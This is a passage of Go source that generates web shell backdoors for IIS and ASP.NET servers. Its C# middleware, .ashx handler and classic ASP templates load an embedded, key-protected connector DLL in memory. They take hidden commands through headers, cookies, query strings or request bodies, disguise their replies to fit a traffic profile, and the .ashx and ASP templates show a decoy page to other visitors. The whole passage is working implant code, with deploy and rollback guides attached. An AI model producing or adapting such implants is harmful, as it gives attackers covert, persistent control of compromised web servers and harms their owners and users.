            byte[] slice = new byte[end - start];
            Buffer.BlockCopy(body, start, slice, 0, slice.Length);
            return slice;
        }

        private static bool HasDispositionName(string hdr, string fieldName)
        {
            int cdIdx = hdr.IndexOf("content-disposition:", StringComparison.OrdinalIgnoreCase);
            if (cdIdx < 0) return false;
            int lineEnd = hdr.IndexOf('\r', cdIdx);
            string line = lineEnd >= 0 ? hdr.Substring(cdIdx, lineEnd - cdIdx) : hdr.Substring(cdIdx);
            string target = "name=\"" + fieldName + "\"";
            int from = 0;
            while (true)
            {
                int idx = line.IndexOf(target, from, StringComparison.Ordinal);
                if (idx < 0) return false;
                if (idx == 0) return true;
                char prev = line[idx - 1];
                if (prev == ';' || prev == ' ' || prev == '\t') return true;
                from = idx + 1;
            }
        }

        private static byte[] ExtractMultipart(byte[] body, string rawCT, string fieldName)
        {
            if (body == null || string.IsNullOrEmpty(rawCT)) return null;
            int bIdx = rawCT.IndexOf("boundary=", StringComparison.OrdinalIgnoreCase);
            if (bIdx < 0) return null;
            string rest = rawCT.Substring(bIdx + 9).Trim();
            string boundary;
            if (rest.StartsWith("\"", StringComparison.Ordinal))
            {
                int q = rest.IndexOf('"', 1);
                if (q < 0) return null;
                boundary = rest.Substring(1, q - 1);
            }
            else
            {
                int semi = rest.IndexOf(';');
                boundary = (semi >= 0 ? rest.Substring(0, semi) : rest).Trim();
            }
            if (boundary.Length == 0) return null;
            byte[] delim = Encoding.UTF8.GetBytes("--" + boundary);
            byte[] sep = new byte[] { 13, 10, 13, 10 };
            int pos = IndexOfBytes(body, delim, 0);
            while (pos >= 0)
            {
                int partStart = pos + delim.Length;
                if (partStart + 1 < body.Length && body[partStart] == 45 && body[partStart + 1] == 45) break;
                if (partStart + 1 < body.Length && body[partStart] == 13 && body[partStart + 1] == 10) partStart += 2;
                int nextPos = IndexOfBytes(body, delim, partStart);
                if (nextPos < 0) break;
                int partEnd = nextPos;
                if (partEnd >= 2 && body[partEnd - 2] == 13 && body[partEnd - 1] == 10) partEnd -= 2;
                int hdrEnd = IndexOfBytes(body, sep, partStart);
                if (hdrEnd >= 0 && hdrEnd < partEnd)
                {
                    string hdr = Encoding.UTF8.GetString(body, partStart, hdrEnd - partStart);
                    if (HasDispositionName(hdr, fieldName))
                    {
                        byte[] part = new byte[partEnd - (hdrEnd + 4)];
                        Buffer.BlockCopy(body, hdrEnd + 4, part, 0, part.Length);
                        return part;
                    }
                }
                pos = nextPos;
            }
            return null;
        }

        private static byte[] DecodeBytes(byte[] raw, string encoding)
        {
            if (raw == null) return null;
            if (encoding == "raw") return raw;
            string s = Encoding.UTF8.GetString(raw).Trim();
            if (s.Length == 0) return null;
            try
            {
                if (encoding == "base64url")
                {
                    if (s.IndexOf('+') >= 0 || s.IndexOf('/') >= 0) return null;
                    string std = s.Replace('-', '+').Replace('_', '/').TrimEnd('=');
                    int pad = (4 - (std.Length % 4)) % 4;
                    if (pad > 0) std = std + new string('=', pad);
                    return Convert.FromBase64String(std);
                }
                if (encoding == "base64") return Convert.FromBase64String(s);
                if (encoding == "hex")
                {
                    if ((s.Length % 2) != 0) return null;
                    byte[] outBytes = new byte[s.Length / 2];
                    for (int i = 0; i < outBytes.Length; i++)
                    {
                        int hi = HexNibble(s[i * 2]);
                        int lo = HexNibble(s[i * 2 + 1]);
                        if (hi < 0 || lo < 0) return null;
                        outBytes[i] = (byte)((hi << 4) | lo);
                    }
                    return outBytes;
                }
            }
            catch
            {
                return null;
            }
            return null;
        }

        private static int HexNibble(char c)
        {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        }

        private static byte[] EncodeBytes(byte[] raw, string encoding)
        {
            if (raw == null) return null;
            if (encoding == "raw") return raw;
            if (encoding == "base64url")
            {
                string s = Convert.ToBase64String(raw).Replace('+', '-').Replace('/', '_').TrimEnd('=');
                return Encoding.UTF8.GetBytes(s);
            }
            if (encoding == "base64") return Encoding.UTF8.GetBytes(Convert.ToBase64String(raw));
            if (encoding == "hex")
            {
                const string hex = "0123456789abcdef";
                byte[] outBytes = new byte[raw.Length * 2];
                for (int i = 0; i < raw.Length; i++)
                {
                    int v = raw[i];
                    outBytes[i * 2] = (byte)hex[(v >> 4) & 0xF];
                    outBytes[i * 2 + 1] = (byte)hex[v & 0xF];
                }
                return outBytes;
            }
            return null;
        }`
}

func generateDotNetWithTrafficProfile(pskHex, keyTag string, dllBytes []byte, tp nnep.TrafficProfile) *GeneratedScript {
	b64Expr := wrapBase64String(dllBytes, "        ", "+")
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)

	content := fmt.Sprintf(`using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.Loader;
using System.Text;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Http;

namespace NoOne.Management
{
    public static class NoOneManagementExtensions
    {
        private const string PskHex = %s;
        private const string KeyTag = %s;
        private const int MinFrameSize = 31;
        private const int MaxWireFrame = %d;
        private const int MaxNonBody = %d;
        private const int MaxReqBytes = %d;
        private const string CfgReqMethod = %s;
        private const string CfgReqCT = %s;
        private static readonly string[] CfgReqMatch = %s;
        private const string CfgReqCarrier = %s;
        private const string CfgReqField = %s;
        private const string CfgReqLeft = %s;
        private const string CfgReqRight = %s;
        private const string CfgReqEnc = %s;
        private const int CfgRespStatus = %d;
        private const string CfgRespCT = %s;
        private static readonly string[] CfgRespHeaders = %s;
        private const bool CfgRespHasCC = %t;
        private const string CfgRespCarrier = %s;
        private const string CfgRespField = %s;
        private const string CfgRespPrefix = %s;
        private const string CfgRespSuffix = %s;
        private const string CfgRespEnc = %s;

        private const string ConnectorB64 =
%s;

        private static readonly Lazy<object> ConnectorInstance = new Lazy<object>(LoadConnector);

        private static object LoadConnector()
        {
            byte[] psk = DecodeBytes(Encoding.UTF8.GetBytes(PskHex), "hex");
            byte[] dll = Convert.FromBase64String(ConnectorB64);
            var alc = new AssemblyLoadContext("noone-connector-" + KeyTag, isCollectible: true);
            using var ms = new MemoryStream(dll, writable: false);
            var asm = alc.LoadFromStream(ms);
            var type = asm.GetType("NoOneConnector")
                ?? throw new InvalidOperationException("NoOneConnector type not found");
            return Activator.CreateInstance(type, new object[] { psk })
                ?? throw new InvalidOperationException("Failed to instantiate NoOneConnector");
        }

        private static byte[] InvokeConnector(object connector, byte[] wire, int nowSec)
        {
            var holder = new byte[1][];
            return connector.Equals(new object[] { wire, holder, nowSec }) ? holder[0] : null;
        }

%s

        private static bool CheckGate(HttpContext context, Dictionary<string, List<string>> cookies, Dictionary<string, List<string>> query)
        {
            if (!string.Equals(context.Request.Method, CfgReqMethod, StringComparison.OrdinalIgnoreCase)) return false;
            string rawCT = context.Request.ContentType ?? "";
            if (CfgReqCT.Length > 0)
            {
                int semi = rawCT.IndexOf(';');
                string media = (semi >= 0 ? rawCT.Substring(0, semi) : rawCT).Trim();
                if (!string.Equals(media, CfgReqCT, StringComparison.OrdinalIgnoreCase)) return false;
            }
            for (int i = 0; i + 3 < CfgReqMatch.Length; i += 4)
            {
                string loc = CfgReqMatch[i];
                string name = CfgReqMatch[i + 1];
                string op = CfgReqMatch[i + 2];
                string val = CfgReqMatch[i + 3];
                bool matched = false;
                if (loc == "header")
                {
                    var vals = context.Request.Headers[name];
                    for (int j = 0; j < vals.Count; j++)
                    {
                        if (MatchVal(vals[j], op, val)) { matched = true; break; }
                    }
                }
                else if (loc == "query")
                {
                    List<string> qvs;
                    if (query.TryGetValue(name, out qvs))
                    {
                        for (int j = 0; j < qvs.Count; j++)
                        {
                            if (MatchVal(qvs[j], op, val)) { matched = true; break; }
                        }
                    }
                }
                else if (loc == "cookie")
                {
                    List<string> cvs;
                    if (cookies.TryGetValue(name, out cvs))
                    {
                        for (int j = 0; j < cvs.Count; j++)
                        {
                            if (MatchVal(cvs[j], op, val)) { matched = true; break; }
                        }
                    }
                }
                else if (loc == "content_type")
                {
                    matched = MatchVal(rawCT, op, val);
                }
                else if (loc == "path")
                {
                    matched = MatchVal(context.Request.Path.Value ?? "", op, val);
                }
                if (!matched) return false;
            }
            return true;
        }

        public static IApplicationBuilder UseNoOneManagement(this IApplicationBuilder app)
        {
            return app.Use(HandleAsync);
        }

        public static async Task HandleAsync(HttpContext context, Func<Task> next)
        {
            var cookies = ParseCookies(context.Request.Headers["Cookie"].ToString());
            var query = ParseQuery(context.Request.QueryString.Value ?? "");
            if (!CheckGate(context, cookies, query))
            {
                await next();
                return;
            }

            byte[] carrier = null;
            bool bufferedBody = false;
            bool isBody = CfgReqCarrier == "raw_body" || CfgReqCarrier == "template" || CfgReqCarrier == "form_field" || CfgReqCarrier == "multipart_field";
            if (isBody)
            {
                var declaredLen = context.Request.ContentLength;
                if (declaredLen.HasValue && declaredLen.Value > MaxReqBytes)
                {
                    await next();
                    return;
                }
                context.Request.EnableBuffering(bufferThreshold: MaxReqBytes);
                bufferedBody = true;
                using var ms = new MemoryStream();
                var chunk = new byte[8192];
                int total = 0;
                bool withinLimit = true;
                int read;
                while ((read = await context.Request.Body.ReadAsync(chunk.AsMemory(0, chunk.Length), context.RequestAborted)) > 0)
                {
                    total += read;
                    if (total > MaxReqBytes) { withinLimit = false; break; }
                    ms.Write(chunk, 0, read);
                }
                if (withinLimit)
                {
                    byte[] rawBody = ms.ToArray();
                    if (CfgReqCarrier == "raw_body") carrier = rawBody;
                    else if (CfgReqCarrier == "template") carrier = ExtractAnchored(rawBody, CfgReqLeft, CfgReqRight);
                    else if (CfgReqCarrier == "form_field")
                    {
                        var fm = ParseQuery(Encoding.UTF8.GetString(rawBody));
                        List<string> fv;
                        if (fm.TryGetValue(CfgReqField, out fv) && fv.Count > 0) carrier = Encoding.UTF8.GetBytes(fv[0]);
                    }
                    else if (CfgReqCarrier == "multipart_field")
                    {
                        carrier = ExtractMultipart(rawBody, context.Request.ContentType ?? "", CfgReqField);
                    }
                }
            }
            else if (CfgReqCarrier == "header")
            {
                var hvs = context.Request.Headers[CfgReqField];
                string hv = hvs.Count > 0 ? (hvs[0] ?? "") : "";
                if (hv.Length > 0 && hv.Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(hv);
            }
            else if (CfgReqCarrier == "cookie")
            {
                List<string> cvs;
                if (cookies.TryGetValue(CfgReqField, out cvs) && cvs.Count > 0 && cvs[0].Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(cvs[0]);
            }
            else if (CfgReqCarrier == "query")
            {
                List<string> qv;
                if (query.TryGetValue(CfgReqField, out qv) && qv.Count > 0 && qv[0].Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(qv[0]);
            }

            byte[] wire = DecodeBytes(carrier, CfgReqEnc);
            if (wire != null && wire.Length >= MinFrameSize && wire.Length <= MaxWireFrame)
            {
                byte[] outWire = null;
                try
                {
                    var connector = ConnectorInstance.Value;
                    int nowSec = (int)DateTimeOffset.UtcNow.ToUnixTimeSeconds();
                    outWire = InvokeConnector(connector, wire, nowSec);
                }
                catch
                {
                    outWire = null;
                }
                if (outWire != null)
                {
                    byte[] enc = EncodeBytes(outWire, CfgRespEnc);
                    if (enc == null || ((CfgRespCarrier == "header" || CfgRespCarrier == "cookie") && enc.Length > MaxNonBody))
                    {
                        context.Response.StatusCode = 500;
                        return;
                    }
                    context.Response.StatusCode = CfgRespStatus;
                    if (!CfgRespHasCC) context.Response.Headers["Cache-Control"] = "no-store";
                    for (int i = 0; i + 1 < CfgRespHeaders.Length; i += 2)
                    {
                        context.Response.Headers[CfgRespHeaders[i]] = CfgRespHeaders[i + 1];
                    }
                    if (CfgRespCT.Length > 0) context.Response.ContentType = CfgRespCT;
                    byte[] body = Array.Empty<byte>();
                    if (CfgRespCarrier == "raw_body") body = enc;
                    else if (CfgRespCarrier == "template")
                    {
                        byte[] pre = Encoding.UTF8.GetBytes(CfgRespPrefix);
                        byte[] suf = Encoding.UTF8.GetBytes(CfgRespSuffix);
                        body = new byte[pre.Length + enc.Length + suf.Length];
                        Buffer.BlockCopy(pre, 0, body, 0, pre.Length);
                        Buffer.BlockCopy(enc, 0, body, pre.Length, enc.Length);
                        Buffer.BlockCopy(suf, 0, body, pre.Length + enc.Length, suf.Length);
                    }
                    else if (CfgRespCarrier == "header")
                    {
                        context.Response.Headers[CfgRespField] = Encoding.UTF8.GetString(enc);
                    }
                    else if (CfgRespCarrier == "cookie")
                    {
                        context.Response.Headers.Append("Set-Cookie", CfgRespField + "=" + Encoding.UTF8.GetString(enc) + "; Path=/; HttpOnly");
                    }
                    context.Response.ContentLength = body.Length;
                    if (body.Length > 0) await context.Response.Body.WriteAsync(body, context.RequestAborted);
                    return;
                }
            }

            if (bufferedBody) context.Request.Body.Position = 0;
            await next();
        }
    }
}
`,
		quoteDoubleString(pskHex),
		quoteDoubleString(keyTag),
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		quoteDoubleString(tp.Request.Method),
		quoteDoubleString(reqCT),
		formatCSharpStringArray(flattenMatchRules(tp.Request.Match), false),
		quoteDoubleString(tp.Request.Carrier.Type),
		quoteDoubleString(tp.Request.Carrier.FieldName),
		quoteDoubleString(tp.Request.Carrier.LeftAnchor),
		quoteDoubleString(tp.Request.Carrier.RightAnchor),
		quoteDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		quoteDoubleString(tp.Response.ContentType),
		formatCSharpStringArray(flattenHeaderPairs(tp.Response.Headers), false),
		hasCacheControlHeader(tp.Response.Headers),
		quoteDoubleString(tp.Response.Carrier.Type),
		quoteDoubleString(tp.Response.Carrier.FieldName),
		quoteDoubleString(respPrefix),
		quoteDoubleString(respSuffix),
		quoteDoubleString(tp.Response.Encoding),
		b64Expr,
		csharpTrafficHelpers(),
	)

	base := generateDotNet(pskHex, keyTag, dllBytes)
	return &GeneratedScript{
		Runtime:       "dotnet",
		Profile:       "aspnet-core",
		Filename:      "NoOneMiddleware.cs",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   base.DeployGuide,
		RollbackGuide: base.RollbackGuide,
		SHA256:        sha256HexString(content),
	}
}

func generateDotNetAshxWithTrafficProfile(pskHex, keyTag string, dllBytes []byte, tp nnep.TrafficProfile) *GeneratedScript {
	b64Expr := wrapBase64String(dllBytes, "        ", "+")
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)

	content := fmt.Sprintf(`<%%@ WebHandler Language="C#" Class="NoOneAspNetHandler" %%>
using System;
using System.Collections.Generic;
using System.IO;
using System.Reflection;
using System.Text;
using System.Web;

public sealed class NoOneAspNetHandler : IHttpHandler
{
    private const string PskHex = %s;
    private const string KeyTag = %s;
    private const int MinFrameSize = 31;
    private const int MaxWireFrame = %d;
    private const int MaxNonBody = %d;
    private const int MaxReqBytes = %d;
    private const string CfgReqMethod = %s;
    private const string CfgReqCT = %s;
    private static readonly string[] CfgReqMatch = %s;
    private const string CfgReqCarrier = %s;
    private const string CfgReqField = %s;
    private const string CfgReqLeft = %s;
    private const string CfgReqRight = %s;
    private const string CfgReqEnc = %s;
    private const int CfgRespStatus = %d;
    private const string CfgRespCT = %s;
    private static readonly string[] CfgRespHeaders = %s;
    private const bool CfgRespHasCC = %t;
    private const string CfgRespCarrier = %s;
    private const string CfgRespField = %s;
    private const string CfgRespPrefix = %s;
    private const string CfgRespSuffix = %s;
    private const string CfgRespEnc = %s;
    private const int CfgFbStatus = %d;
    private const string CfgFbCT = %s;
    private const string CfgFbBody = %s;
    private static readonly object LoadLock = new object();
    private static volatile object _connector;

    private const string ConnectorB64 =
%s;

    private static object GetConnector()
    {
        if (_connector != null) return _connector;
        lock (LoadLock)
        {
            if (_connector != null) return _connector;
            byte[] key = DecodeBytes(Encoding.UTF8.GetBytes(PskHex), "hex");
            byte[] dll = Convert.FromBase64String(ConnectorB64);
            Assembly asm = Assembly.Load(dll);
            Type t = asm.GetType("NoOneConnector", true);
            _connector = Activator.CreateInstance(t, new object[] { key });
            return _connector;
        }
    }

%s

    public bool IsReusable { get { return true; } }

    public void ProcessRequest(HttpContext context)
    {
        byte[] outWire = null;
        string rawCT = context.Request.ContentType ?? "";
        Dictionary<string, List<string>> cookies = ParseCookies(context.Request.Headers["Cookie"] ?? "");
        Dictionary<string, List<string>> query = ParseQuery(context.Request.Url != null ? context.Request.Url.Query : "");

        bool gateOk = string.Equals(context.Request.HttpMethod, CfgReqMethod, StringComparison.OrdinalIgnoreCase);
        if (gateOk && CfgReqCT.Length > 0)
        {
            int semi = rawCT.IndexOf(';');
            string media = (semi >= 0 ? rawCT.Substring(0, semi) : rawCT).Trim();
            gateOk = string.Equals(media, CfgReqCT, StringComparison.OrdinalIgnoreCase);
        }
        if (gateOk)
        {
            for (int i = 0; i + 3 < CfgReqMatch.Length; i += 4)
            {
                string loc = CfgReqMatch[i];
                string name = CfgReqMatch[i + 1];
                string op = CfgReqMatch[i + 2];
                string val = CfgReqMatch[i + 3];
                bool matched = false;
                if (loc == "header")
                {
                    string[] vals = context.Request.Headers.GetValues(name);
                    if (vals != null)
                    {
                        for (int j = 0; j < vals.Length; j++)
                        {
                            if (MatchVal(vals[j], op, val)) { matched = true; break; }
                        }
                    }
                }
                else if (loc == "query")
                {
                    List<string> qvs;
                    if (query.TryGetValue(name, out qvs))
                    {
                        for (int j = 0; j < qvs.Count; j++)
                        {
                            if (MatchVal(qvs[j], op, val)) { matched = true; break; }
                        }
                    }
                }
                else if (loc == "cookie")
                {
                    List<string> cvs;
                    if (cookies.TryGetValue(name, out cvs))
                    {
                        for (int j = 0; j < cvs.Count; j++)
                        {
                            if (MatchVal(cvs[j], op, val)) { matched = true; break; }
                        }
                    }
                }
                else if (loc == "content_type")
                {
                    matched = MatchVal(rawCT, op, val);
                }
                else if (loc == "path")
                {
                    matched = MatchVal(context.Request.Path ?? "", op, val);
                }
                if (!matched) { gateOk = false; break; }
            }
        }

        if (gateOk)
        {
            byte[] carrier = null;
            bool isBody = CfgReqCarrier == "raw_body" || CfgReqCarrier == "template" || CfgReqCarrier == "form_field" || CfgReqCarrier == "multipart_field";
            if (isBody)
            {
                int declaredLen = context.Request.ContentLength;
                if (declaredLen < 0 || declaredLen <= MaxReqBytes)
                {
                    using (MemoryStream ms = new MemoryStream())
                    {
                        byte[] buf = new byte[8192];
                        int total = 0;
                        int n;
                        bool overflow = false;
                        while ((n = context.Request.InputStream.Read(buf, 0, buf.Length)) > 0)
                        {
                            total += n;
                            if (total > MaxReqBytes) { overflow = true; break; }
                            ms.Write(buf, 0, n);
                        }
                        if (!overflow)
                        {
                            byte[] rawBody = ms.ToArray();
                            if (CfgReqCarrier == "raw_body") carrier = rawBody;
                            else if (CfgReqCarrier == "template") carrier = ExtractAnchored(rawBody, CfgReqLeft, CfgReqRight);
                            else if (CfgReqCarrier == "form_field")
                            {
                                Dictionary<string, List<string>> fm = ParseQuery(Encoding.UTF8.GetString(rawBody));
                                List<string> fv;
                                if (fm.TryGetValue(CfgReqField, out fv) && fv.Count > 0) carrier = Encoding.UTF8.GetBytes(fv[0]);
                            }
                            else if (CfgReqCarrier == "multipart_field")
                            {
                                carrier = ExtractMultipart(rawBody, rawCT, CfgReqField);
                            }
                        }
                    }
                }
            }
            else if (CfgReqCarrier == "header")
            {
                string[] hvs = context.Request.Headers.GetValues(CfgReqField);
                string hv = (hvs != null && hvs.Length > 0) ? (hvs[0] ?? "") : "";
                if (!string.IsNullOrEmpty(hv) && hv.Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(hv);
            }
            else if (CfgReqCarrier == "cookie")
            {
                List<string> cvs;
                if (cookies.TryGetValue(CfgReqField, out cvs) && cvs.Count > 0 && cvs[0].Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(cvs[0]);
            }
            else if (CfgReqCarrier == "query")
            {
                List<string> qv;
                if (query.TryGetValue(CfgReqField, out qv) && qv.Count > 0 && qv[0].Length <= MaxNonBody) carrier = Encoding.UTF8.GetBytes(qv[0]);
            }

            byte[] wire = DecodeBytes(carrier, CfgReqEnc);
            if (wire != null && wire.Length >= MinFrameSize && wire.Length <= MaxWireFrame)
            {
                try
                {
                    object connector = GetConnector();
                    int nowSec = (int)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
                    byte[][] holder = new byte[1][];
                    if (connector.Equals(new object[] { wire, holder, nowSec }))
                    {
                        outWire = holder[0];
                    }
                }
                catch
                {
                    outWire = null;
                }
            }
        }

        if (outWire != null)
        {
            byte[] enc = EncodeBytes(outWire, CfgRespEnc);
            context.Response.Clear();
            if (enc == null || ((CfgRespCarrier == "header" || CfgRespCarrier == "cookie") && enc.Length > MaxNonBody))
            {
                context.Response.StatusCode = 500;
                return;
            }
            context.Response.StatusCode = CfgRespStatus;
            if (!CfgRespHasCC) context.Response.AppendHeader("Cache-Control", "no-store");
            for (int i = 0; i + 1 < CfgRespHeaders.Length; i += 2)
            {
                context.Response.AppendHeader(CfgRespHeaders[i], CfgRespHeaders[i + 1]);
            }
            if (CfgRespCT.Length > 0) context.Response.ContentType = CfgRespCT;
            byte[] body = new byte[0];
            if (CfgRespCarrier == "raw_body") body = enc;
            else if (CfgRespCarrier == "template")
            {
                byte[] pre = Encoding.UTF8.GetBytes(CfgRespPrefix);
                byte[] suf = Encoding.UTF8.GetBytes(CfgRespSuffix);
                body = new byte[pre.Length + enc.Length + suf.Length];
                Buffer.BlockCopy(pre, 0, body, 0, pre.Length);
                Buffer.BlockCopy(enc, 0, body, pre.Length, enc.Length);
                Buffer.BlockCopy(suf, 0, body, pre.Length + enc.Length, suf.Length);
            }
            else if (CfgRespCarrier == "header")
            {
                context.Response.AppendHeader(CfgRespField, Encoding.UTF8.GetString(enc));
            }
            else if (CfgRespCarrier == "cookie")
            {
                context.Response.AppendHeader("Set-Cookie", CfgRespField + "=" + Encoding.UTF8.GetString(enc) + "; Path=/; HttpOnly");
            }
            context.Response.AddHeader("Content-Length", body.Length.ToString());
            if (body.Length > 0) context.Response.OutputStream.Write(body, 0, body.Length);
            return;
        }

        context.Response.Clear();
        context.Response.StatusCode = CfgFbStatus;
        if (CfgFbCT.Length > 0) context.Response.ContentType = CfgFbCT;
        context.Response.Write(CfgFbBody);
    }
}
`,
		quoteScriptBlockDoubleString(pskHex),
		quoteScriptBlockDoubleString(keyTag),
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		quoteScriptBlockDoubleString(tp.Request.Method),
		quoteScriptBlockDoubleString(reqCT),
		formatCSharpStringArray(flattenMatchRules(tp.Request.Match), true),
		quoteScriptBlockDoubleString(tp.Request.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Request.Carrier.FieldName),
		quoteScriptBlockDoubleString(tp.Request.Carrier.LeftAnchor),
		quoteScriptBlockDoubleString(tp.Request.Carrier.RightAnchor),
		quoteScriptBlockDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		quoteScriptBlockDoubleString(tp.Response.ContentType),
		formatCSharpStringArray(flattenHeaderPairs(tp.Response.Headers), true),
		hasCacheControlHeader(tp.Response.Headers),
		quoteScriptBlockDoubleString(tp.Response.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Response.Carrier.FieldName),
		quoteScriptBlockDoubleString(respPrefix),
		quoteScriptBlockDoubleString(respSuffix),
		quoteScriptBlockDoubleString(tp.Response.Encoding),
		tp.Response.FallbackStatus,
		quoteScriptBlockDoubleString(tp.Response.FallbackContentType),
		quoteScriptBlockDoubleString(tp.Response.FallbackBody),
		b64Expr,
		csharpTrafficHelpers(),
	)

	base := generateDotNetAshx(pskHex, keyTag, dllBytes)
	return &GeneratedScript{
		Runtime:       "dotnet",
		Profile:       "iis-ashx",
		Filename:      "noone.ashx",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   base.DeployGuide,
		RollbackGuide: base.RollbackGuide,
		SHA256:        sha256HexString(content),
	}
}

// ==================== Classic ASP (IIS ES3 JScript) ====================

func formatES3StringArray(items []string) string {
	var b strings.Builder
	b.WriteByte('[')
	for i, s := range items {
		if i > 0 {
			b.WriteString(", ")
		}
		b.WriteString(quoteScriptBlockDoubleString(s))
	}
	b.WriteByte(']')
	return b.String()
}

func generateASPWithTrafficProfile(pskHex string, aspBytes []byte, tp nnep.TrafficProfile) *GeneratedScript {
	src := string(aspBytes)
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)

	adapter := fmt.Sprintf(`// BEGIN HTTP ADAPTER
(function () {
    if (typeof Request === "undefined" || typeof Response === "undefined") return;
    var NN_PSK_HEX = %s;
    var NN_MIN_FRAME = 31;
    var NN_MAX_WIRE = %d;
    var NN_MAX_NON_BODY = %d;
    var NN_MAX_REQ = %d;
    var NN_REQ_METHOD = %s;
    var NN_REQ_CT = %s;
    var NN_REQ_MATCH = %s;
    var NN_REQ_CARRIER = %s;
    var NN_REQ_FIELD = %s;
    var NN_REQ_LEFT = %s;
    var NN_REQ_RIGHT = %s;
    var NN_REQ_ENC = %s;
    var NN_RESP_STATUS = %d;
    var NN_RESP_CT = %s;
    var NN_RESP_HEADERS = %s;
    var NN_RESP_HAS_CC = %t;
    var NN_RESP_CARRIER = %s;
    var NN_RESP_FIELD = %s;
    var NN_RESP_PREFIX = %s;
    var NN_RESP_SUFFIX = %s;
    var NN_RESP_ENC = %s;
    var NN_FB_STATUS = %d;
    var NN_FB_CT = %s;
    var NN_FB_BODY = %s;

    function nnTrim(s) {
        return String(s || "").replace(/^\s+|\s+$/g, "");
    }
    function nnSv(name) {
        try {
            var v = Request.ServerVariables(name);
            return v ? String(v) : "";
        } catch (e) {
            return "";
        }
    }
    function nnUrlDecode(s) {
        var rep = String(s || "").replace(/\+/g, " ");
        try { return decodeURIComponent(rep); } catch (e) { return rep; }
    }
    function nnParseHeaders() {
        var map = {};
        var raw = nnSv("ALL_RAW");
        if (raw) {
            var lines = raw.split(/\r?\n/);
            var i;
            for (i = 0; i < lines.length; i++) {
                var line = lines[i];
                var colon = line.indexOf(":");
                if (colon > 0) {
                    var k = nnTrim(line.substring(0, colon)).toLowerCase();
                    var v = nnTrim(line.substring(colon + 1));
                    if (k) {
                        if (!map[k]) map[k] = [];
                        map[k].push(v);
                    }
                }
            }
        }
        return map;
    }
    function nnGetHeaderVals(hdrMap, name) {
        var key = String(name || "").toLowerCase();
        if (hdrMap[key] && hdrMap[key].length > 0) return hdrMap[key];
        var svName = "HTTP_" + key.toUpperCase().replace(/-/g, "_");
        var v = nnSv(svName);
        if (v) return [v];
        if (key === "content-type") {
            var ct = nnSv("CONTENT_TYPE");
            if (ct) return [ct];
        }
        return [];
    }
    function nnParsePairs(raw, sep, doDecode) {
        var map = {};
        if (!raw) return map;
        var parts = String(raw).split(sep);
        var i;
        for (i = 0; i < parts.length; i++) {
            var part = doDecode ? parts[i] : nnTrim(parts[i]);
            if (!part) continue;
            var eq = part.indexOf("=");
            var k = eq >= 0 ? part.substring(0, eq) : part;
            var v = eq >= 0 ? part.substring(eq + 1) : "";
            k = doDecode ? nnUrlDecode(k) : nnTrim(k);
            v = doDecode ? nnUrlDecode(v) : nnTrim(v);
            if (k) {
                if (!map[k]) map[k] = [];
                map[k].push(v);
            }
        }
        return map;
    }
    function nnMatchVal(actual, op, expected) {
        if (op === "exists") return typeof actual === "string" && actual.length > 0;
        if (typeof actual !== "string") return false;
        if (op === "exact") return actual === expected;
        if (op === "prefix") return expected.length === 0 || actual.indexOf(expected) === 0;
        if (op === "contains") return expected.length === 0 || actual.indexOf(expected) >= 0;
        return false;
    }
    function nnIndexOfBytes(hay, needle, from) {
        if (needle.length === 0) return from;
        var max = hay.length - needle.length, i, j;
        for (i = from; i <= max; i++) {
            j = 0;
            while (j < needle.length && hay[i + j] === needle[j]) j++;
            if (j === needle.length) return i;
        }
        return -1;
    }
    function nnExtractAnchored(body, left, right) {
        if (!body) return null;
        if (!left && !right) return body;
        var start = 0;
        if (left) {
            var lb = nnepStrToBytes(left);
            var idx = nnIndexOfBytes(body, lb, 0);
            if (idx < 0) return null;
            start = idx + lb.length;
        }
        var end = body.length;
        if (right) {
            var rb = nnepStrToBytes(right);
            var rIdx = nnIndexOfBytes(body, rb, start);
            if (rIdx < 0) return null;
            end = rIdx;
        }
        return nnepSlice(body, start, end - start);
    }
    function nnHasDispName(hdr, fieldName) {
        var lower = hdr.toLowerCase();
        var cdIdx = lower.indexOf("content-disposition:");
        if (cdIdx < 0) return false;
        var lineEnd = hdr.indexOf("\r", cdIdx);
        var line = lineEnd >= 0 ? hdr.substring(cdIdx, lineEnd) : hdr.substring(cdIdx);
        var target = "name=\"" + fieldName + "\"";
        var from = 0;
        while (true) {
            var idx = line.indexOf(target, from);
            if (idx < 0) return false;
            if (idx === 0) return true;
            var prev = line.charAt(idx - 1);
            if (prev === ";" || prev === " " || prev === "\t") return true;
            from = idx + 1;
        }
    }
    function nnExtractMultipart(body, rawCT, fieldName) {
        if (!body || !rawCT) return null;
        var m = /boundary=(?:"([^"]+)"|([^;\s]+))/i.exec(rawCT);
        if (!m) return null;
        var boundary = m[1] || m[2];
        if (!boundary) return null;
        var delim = nnepStrToBytes("--" + boundary);
        var sep = [13, 10, 13, 10];
        var pos = nnIndexOfBytes(body, delim, 0);
        while (pos >= 0) {
            var partStart = pos + delim.length;
            if (partStart + 1 < body.length && body[partStart] === 45 && body[partStart + 1] === 45) break;
